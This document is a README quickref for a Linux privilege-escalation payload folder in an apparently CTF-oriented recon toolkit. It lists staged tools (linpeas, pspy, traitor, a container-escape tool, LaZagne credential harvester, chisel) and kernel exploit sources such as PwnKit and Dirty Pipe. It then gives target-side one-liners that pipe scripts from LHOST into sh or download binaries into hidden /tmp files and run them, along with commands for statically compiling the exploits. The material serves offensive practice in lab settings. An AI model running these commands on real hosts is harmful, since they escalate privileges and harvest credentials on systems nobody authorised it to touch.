# privesc-linux — syntax quickref

This folder is populated by the `privesc-linux` stage of `winrecon.sh`. It stages Linux triage/privesc payloads so you can serve them to a shell on target.

See `../../modules/privesc-linux.sh` for the exact fetch list.

## Populate the bundle

```sh
./winrecon.sh -t <ip> privesc-linux     # idempotent — only fetches what's missing
```

What lands here:
- Enumerators: `linpeas.sh`, `linpeas_small.sh`, `lse.sh`, `LinEnum.sh`, `linuxprivchecker.py`, `linux-exploit-suggester.sh`
- Process-watcher (static, no deps): `pspy32`, `pspy32s`, `pspy64`, `pspy64s`
- Autonomous: `traitor-amd64`
- Container escape: `cdk_linux_amd64`
- Credentials (post-foothold): `lazagne-linux`
- Static networking helpers: `socat-x86_64`, `ncat-x86_64`, `nmap-x86_64`, `busybox-x86_64`, `chisel_linux_amd64.gz`
- Shell stabilizer: `stty-stabilizer.sh`
- Kernel-exploit sources: `dirtypipe-poc.c`, `dirtycow-poc.c`, `pwnkit-poc.c`, `sudoedit-cve-2023-22809.sh`, `overlayfs-cve-2023-0386.c`
- Reference: `gtfobins-index.txt` — cached list of GTFOBins entries

## Serve

```sh
cd /home/D3xt3R/Workspace/CTF/win-recon/payloads/privesc-linux
python3 -m http.server 4444
```

## Target-side one-liners

The exact invocations are printed by `./winrecon.sh -t T privesc-linux` and also live in `../../loot/<target>/latest/privesc-linux.log`. Rough shapes:

```sh
# Enumeration (pipe-to-sh keeps footprint minimal)
curl -sL http://LHOST:4444/linpeas.sh | sh | tee /tmp/l.txt
wget -qO- http://LHOST:4444/linux-exploit-suggester.sh | sh

# Watch cron / short-lived processes
wget -qO /tmp/.p http://LHOST:4444/pspy64s && chmod +x /tmp/.p && /tmp/.p -pf -i 1000

# Autonomous enum+PE
wget -qO /tmp/.t http://LHOST:4444/traitor-amd64 && chmod +x /tmp/.t && /tmp/.t -a

# Container escape probe
wget -qO /tmp/.c http://LHOST:4444/cdk_linux_amd64 && chmod +x /tmp/.c && /tmp/.c evaluate

# Zero-tooling 60-second triage
id; uname -a; cat /etc/*release* 2>/dev/null
sudo -l 2>/dev/null
find / -perm -4000 -type f 2>/dev/null
getcap -r / 2>/dev/null
cat /etc/crontab /etc/cron.*/* 2>/dev/null
test -f /.dockerenv && echo "IN DOCKER"
```

## Compiling kernel-exploit sources

Static-link so they drop onto hosts without a toolchain:

```sh
musl-gcc -O2 -static pwnkit-poc.c       -o pwnkit
musl-gcc -O2 -static dirtypipe-poc.c    -o dpipe
musl-gcc -O2 -static overlayfs-cve-2023-0386.c -o overlay
```
